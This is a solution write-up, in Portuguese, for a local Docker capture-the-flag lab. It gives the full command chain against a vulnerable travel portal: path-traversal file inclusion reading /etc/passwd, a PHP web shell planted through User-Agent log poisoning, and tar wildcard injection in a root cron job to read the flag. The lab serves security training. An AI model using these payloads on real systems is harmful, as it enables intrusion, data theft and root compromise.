# SOLUTION - Voyage CTF

> **Spoiler:** este documento contem a cadeia completa e a flag.

## Visao geral da cadeia

1. LFI em `folheto.php?arquivo=` para ler arquivos do sistema.
2. Log poisoning no `User-Agent` e inclusao do `access.log` para RCE como
   `www-data`.
3. Abuso do cron `tar czf backup.tar.gz *` em `/var/backups` para executar
   comandos como `root` e ler `/root/flag.txt`.

## 0. Subir o laboratorio

```bash
docker compose up -d --build
```

Confirme que o portal responde:

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://localhost:18080/
```

Saida esperada:

```text
200
```

## 1. Reconhecimento do portal

A pagina de destinos entrega os folhetos por um parametro `arquivo`:

```bash
curl -s http://localhost:18080/destinos.php | grep -o 'folheto.php?arquivo=[^"]*'
```

Saida esperada (a ordem pode variar):

```text
folheto.php?arquivo=folhetos/lisboa.pdf
folheto.php?arquivo=folhetos/paris.pdf
folheto.php?arquivo=folhetos/rio.pdf
```

A pagina "Sobre" cita `ops@voyage.local` e `atendente@voyage.local`. O e-mail de
operacoes e a pista de contexto para o servidor `web01`.

## 2. LFI - leitura de `/etc/passwd`

O parametro `arquivo` e incluido sem validacao de caminho. Use path traversal:

```bash
curl -s 'http://localhost:18080/folheto.php?arquivo=../../../../etc/passwd'
```

Evidencia de sucesso: a resposta contem a linha do usuario `ops` e do usuario
`atendente`, por exemplo:

```text
ops:x:1000:1000::/home/ops:/bin/bash
atendente:x:1001:1001::/home/atendente:/bin/bash
```

Tambem e possivel usar caminho absoluto:

```bash
curl -s 'http://localhost:18080/folheto.php?arquivo=/etc/passwd'
```

## 3. Pistas internas

Leia a nota de deploy:

```bash
curl -s 'http://localhost:18080/folheto.php?arquivo=../../../../srv/notas/deploy.txt'
```

Ela confirma os logs do Apache e a rotina de backup:

```text
Logs do Apache: /var/log/apache2/access.log
Backups automaticos: /var/backups (rotina de cron do root)
```

Leia o cron:

```bash
curl -s 'http://localhost:18080/folheto.php?arquivo=../../../../etc/cron.d/backup'
```

Saida esperada:

```text
* * * * * root cd /var/backups && tar czf backup.tar.gz *
```

O uso de `*` sem `--sort` ou caminho seguro permite o ataque de wildcard do
`tar`.

## 4. Log poisoning - RCE como `www-data`

O Apache grava o `User-Agent` no `access.log`. Envie um `User-Agent` com codigo
PHP:

```bash
curl -s -A "<?php system(\$_GET['c']); ?>" http://localhost:18080/ >/dev/null
```

Agora inclua o log via LFI e passe o comando em `c`:

```bash
curl -s 'http://localhost:18080/folheto.php?arquivo=/var/log/apache2/access.log&c=id'
```

Evidencia de sucesso: a resposta contem algo como:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data),...
```

Confirme o diretorio de backup:

```bash
curl -sG 'http://localhost:18080/folheto.php' \
  --data-urlencode 'arquivo=/var/log/apache2/access.log' \
  --data-urlencode 'c=ls -ld /var/backups'
```

O diretorio deve estar gravavel por `www-data` (modo `777` no laboratorio).

## 5. Privesc - tar wildcard no cron do root

Crie o script que sera executado pelo `tar` e os dois arquivos que o GNU tar
interpreta como opcoes:

```bash
curl -sG 'http://localhost:18080/folheto.php' \
  --data-urlencode 'arquivo=/var/log/apache2/access.log' \
  --data-urlencode 'c=cd /var/backups && printf "cp /root/flag.txt /tmp/flag.txt\nchmod 644 /tmp/flag.txt\n" > exploit.sh && chmod +x exploit.sh && touch -- "--checkpoint=1" "--checkpoint-action=exec=sh exploit.sh"'
```

Confira os arquivos criados:

```bash
curl -sG 'http://localhost:18080/folheto.php' \
  --data-urlencode 'arquivo=/var/log/apache2/access.log' \
  --data-urlencode 'c=ls -la /var/backups'
```

O cron roda a cada minuto. Aguarde a proxima execucao:

```bash
sleep 70
```

Leia a flag copiada pelo `root`:

```bash
curl -sG 'http://localhost:18080/folheto.php' \
  --data-urlencode 'arquivo=/var/log/apache2/access.log' \
  --data-urlencode 'c=cat /tmp/flag.txt'
```

Evidencia de sucesso:

```text
VOYAGE{tar_w1ldc4rd_t0_r00t}
```

## 6. Limpeza

```bash
docker compose down -v
```

## Por que cada etapa funciona

- `folheto.php` usa `include($arquivo)` sem normalizar ou restringir o caminho.
- O Apache registra o `User-Agent` bruto no `access.log`, e o LFI inclui esse log
  como PHP.
- `/var/backups` esta gravavel por `www-data` e o cron do `root` executa
  `tar czf backup.tar.gz *`. O GNU tar trata nomes de arquivo que comecam com
  `--` como opcoes, permitindo `--checkpoint-action=exec=...`.
- O script `exploit.sh` roda como `root` e copia `/root/flag.txt` para
  `/tmp/flag.txt` com permissao de leitura.
